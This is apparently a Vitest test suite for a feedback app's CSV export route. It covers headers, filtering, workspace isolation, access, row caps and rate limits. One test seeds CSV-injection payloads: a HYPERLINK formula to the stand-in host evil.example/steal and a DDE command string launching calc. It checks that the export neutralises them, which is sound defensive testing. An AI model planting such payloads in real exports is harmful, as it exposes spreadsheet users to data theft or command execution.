import { beforeEach, describe, expect, it, vi } from "vitest";
import Papa from "papaparse";
import { asUser, authMock, jsonReq } from "../helpers/http";

vi.mock("@/lib/auth", () => authMock());
vi.mock("@/lib/prisma", async () => ({ prisma: (await import("../helpers/db")).testPrisma }));

import { makeWorkspace, resetDb, testPrisma } from "../helpers/db";
import { feedbackHash } from "@/lib/server-utils";
import * as feedbackRoute from "@/app/api/feedback/route";
import * as exportRoute from "@/app/api/feedback/export/route";
import { EXPORT } from "@/lib/rate-limit-rules";

type World = Awaited<ReturnType<typeof makeWorkspace>>;
let A: World, B: World;
const get = (route: { GET: (r: Request) => Promise<Response> }, qs = "") =>
  route.GET(jsonReq("GET", undefined, `http://localhost/api/feedback${qs ? `?${qs}` : ""}`));
const parseCsv = async (res: Response) => {
  const bytes = new Uint8Array(await res.arrayBuffer());
  const hasBom = bytes[0] === 0xef && bytes[1] === 0xbb && bytes[2] === 0xbf; // what Excel looks for; res.text() would hide it
  const text = new TextDecoder("utf-8").decode(bytes);
  const rows = Papa.parse<string[]>(text.trimEnd(), { skipEmptyLines: true }).data;
  return { header: rows[0], rows: rows.slice(1), text, hasBom };
};

async function mk(ws: string, content: string, o: Record<string, unknown> = {}) {
  const submittedAt = (o.submittedAt as Date) ?? new Date();
  return testPrisma.feedback.create({
    data: {
      workspaceId: ws,
      content,
      channel: "SUPPORT_TICKET",
      submittedAt,
      contentHash: feedbackHash(content, String(o.channel ?? "SUPPORT_TICKET"), String(o.customerLabel ?? ""), submittedAt),
      ...o,
    },
  });
}

beforeEach(async () => {
  await resetDb();
  A = await makeWorkspace("Acme");
  B = await makeWorkspace("Globex");
  asUser(null);
});

describe("CSV export", () => {
  it("downloads a well-formed file: headers, filename, no-store, row count, and content that survives commas, quotes and line breaks", async () => {
    const tricky = 'He said "this export is broken", then\nleft the call';
    await mk(A.ws.id, tricky, {
      customerLabel: "Zoë 日本語, Inc.",
      sentiment: "NEGATIVE",
      sentimentScore: -0.8,
      featureArea: "Reports",
      classificationStatus: "CLASSIFIED",
    });
    await mk(A.ws.id, "Plain second item", {});
    asUser(A.analyst.id);
    const res = await get(exportRoute);
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toBe("text/csv; charset=utf-8");
    expect(res.headers.get("content-disposition")).toMatch(/^attachment; filename="loop-feedback-\d{4}-\d{2}-\d{2}\.csv"$/);
    expect(res.headers.get("cache-control")).toBe("private, no-store");
    expect(res.headers.get("x-loop-rows")).toBe("2");
    expect(res.headers.get("x-loop-truncated")).toBe("false");
    const { header, rows, hasBom } = await parseCsv(res);
    expect(hasBom).toBe(true);
    expect(header).toEqual([
      "id",
      "received",
      "channel",
      "customer",
      "sentiment",
      "sentiment_score",
      "feature_area",
      "themes",
      "status",
      "classification",
      "content",
    ]);
    expect(rows).toHaveLength(2);
    const row = rows.find((r) => r[10].startsWith("He said"))!;
    expect(row[10]).toBe(tricky);
    expect(row.slice(2, 9)).toEqual(["SUPPORT_TICKET", "Zoë 日本語, Inc.", "NEGATIVE", "-0.8", "Reports", "", "NEW"]);
  });

  it("includes theme names, and gives exactly the rows the inbox shows for the same filters", async () => {
    const t = await testPrisma.theme.create({ data: { workspaceId: A.ws.id, name: "Export problems" } });
    const f1 = await mk(A.ws.id, "The PDF export crashes every time", { sentiment: "NEGATIVE", channel: "APP_STORE_REVIEW" });
    await testPrisma.feedbackTheme.create({ data: { workspaceId: A.ws.id, feedbackId: f1.id, themeId: t.id } });
    await mk(A.ws.id, "Exporting to PDF fails with a timeout", { sentiment: "NEGATIVE", channel: "SUPPORT_TICKET" });
    await mk(A.ws.id, "Love the onboarding checklist", { sentiment: "POSITIVE", channel: "NPS_SURVEY", status: "REVIEWED" });
    asUser(A.analyst.id);
    for (const qs of [
      "",
      "sentiment=NEGATIVE",
      "channel=NPS_SURVEY",
      "status=REVIEWED",
      "q=export",
      `theme=${t.id}`,
      "sentiment=NEGATIVE&channel=APP_STORE_REVIEW",
      "q=%22onboarding%20checklist%22",
    ]) {
      const list = await (await get(feedbackRoute, `${qs}${qs ? "&" : ""}pageSize=100`)).json();
      const csv = await parseCsv(await get(exportRoute, qs));
      expect(csv.rows.map((r) => r[0]).sort(), qs).toEqual(list.data.items.map((i: { id: string }) => i.id).sort());
    }
    const themed = await parseCsv(await get(exportRoute, `theme=${t.id}`));
    expect(themed.rows[0][7]).toBe("Export problems");
  });

  it("ignores paging parameters: the whole matching set is exported, not one page", async () => {
    for (let i = 0; i < 25; i++)
      await mk(A.ws.id, `Paging sample number ${i} about exports`, { submittedAt: new Date(Date.now() - i * 60_000) });
    asUser(A.analyst.id);
    expect((await parseCsv(await get(exportRoute, "page=2&pageSize=5"))).rows).toHaveLength(25);
  });

  it("customer filter is exact and case-insensitive, and never matches another workspace's customer of the same name", async () => {
    await mk(A.ws.id, "From Brightside, first", { customerLabel: "Brightside Dental" });
    await mk(A.ws.id, "From Brightside, second", { customerLabel: "BRIGHTSIDE dental" });
    await mk(A.ws.id, "From a similar name", { customerLabel: "Brightside Dental Group" });
    await mk(B.ws.id, "Globex also has a Brightside Dental", { customerLabel: "Brightside Dental" });
    asUser(A.analyst.id);
    const qs = `customer=${encodeURIComponent("brightside dental")}`;
    const csv = await parseCsv(await get(exportRoute, qs));
    expect(csv.rows.map((r) => r[10]).sort()).toEqual(["From Brightside, first", "From Brightside, second"]);
    const list = await (await get(feedbackRoute, qs)).json();
    expect(list.data.total).toBe(2);
    expect((await get(feedbackRoute, `customer=${"x".repeat(121)}`)).status).toBe(400);
  });

  it("never includes another workspace's data, even when searching for words only they use", async () => {
    await mk(A.ws.id, "Acme item about invoices", {});
    await mk(B.ws.id, "Globex secret roadmap leak", { customerLabel: "Globex VIP" });
    asUser(A.analyst.id);
    const all = await parseCsv(await get(exportRoute));
    expect(all.text).not.toMatch(/Globex|secret roadmap/);
    const probe = await parseCsv(await get(exportRoute, "q=roadmap"));
    expect(probe.rows).toHaveLength(0);
    asUser(B.analyst.id);
    expect((await parseCsv(await get(exportRoute))).text).not.toContain("Acme item");
  });

  it("neutralises spreadsheet formulas in customer text and labels (CSV injection)", async () => {
    await mk(A.ws.id, '=HYPERLINK("http://evil.example/steal","Click for refund")', {
      customerLabel: "-cmd|' /C calc'!A0",
      sentiment: "NEGATIVE",
      sentimentScore: -0.9,
    });
    await mk(A.ws.id, "+1+1 is how I rate it", { customerLabel: "@attacker" });
    asUser(A.analyst.id);
    const { rows } = await parseCsv(await get(exportRoute));
    for (const r of rows) {
      expect(r[10].startsWith("'"), r[10]).toBe(true);
      expect(r[3].startsWith("'"), r[3]).toBe(true);
    }
    expect(rows.find((r) => r[4] === "NEGATIVE")![5]).toBe("-0.9"); // real numbers are not altered
  });

  it("is available to viewers (read access), refused when signed out, and rejects invalid filters", async () => {
    await mk(A.ws.id, "Visible to everyone in the workspace", {});
    asUser(null);
    expect((await get(exportRoute)).status).toBe(401);
    asUser(A.viewer.id);
    expect((await get(exportRoute)).status).toBe(200);
    expect((await get(exportRoute, "sentiment=FAX")).status).toBe(400);
    expect((await get(exportRoute, "from=03-01-2026")).status).toBe(400);
  });

  it("caps very large exports at 5,000 rows and says so", async () => {
    await testPrisma.$executeRaw`
      INSERT INTO "Feedback" (id, "workspaceId", content, channel, "contentHash", status, "classificationStatus", "submittedAt", "createdAt", "updatedAt")
      SELECT 'bulk' || g, ${A.ws.id}, 'Bulk row ' || g, 'SUPPORT_TICKET'::"Channel", md5(g::text), 'NEW'::"FeedbackStatus", 'PENDING'::"ClassificationStatus", now() - (g * interval '1 minute'), now(), now()
      FROM generate_series(1, 5003) g`;
    asUser(A.analyst.id);
    const res = await get(exportRoute);
    expect(res.headers.get("x-loop-rows")).toBe("5000");
    expect(res.headers.get("x-loop-truncated")).toMatch(/^true/);
    expect((await parseCsv(res)).rows).toHaveLength(5000);
  }, 30_000);

  it("is rate limited per user", async () => {
    await mk(A.ws.id, "One row is enough", {});
    asUser(A.analyst.id);
    for (let i = 0; i < EXPORT.limit; i++) expect((await get(exportRoute)).status).toBe(200);
    const blocked = await get(exportRoute);
    expect(blocked.status).toBe(429);
    expect(blocked.headers.get("retry-after")).toBeTruthy();
    asUser(A.admin.id);
    expect((await get(exportRoute)).status).toBe(200); // a colleague is unaffected
  });
});
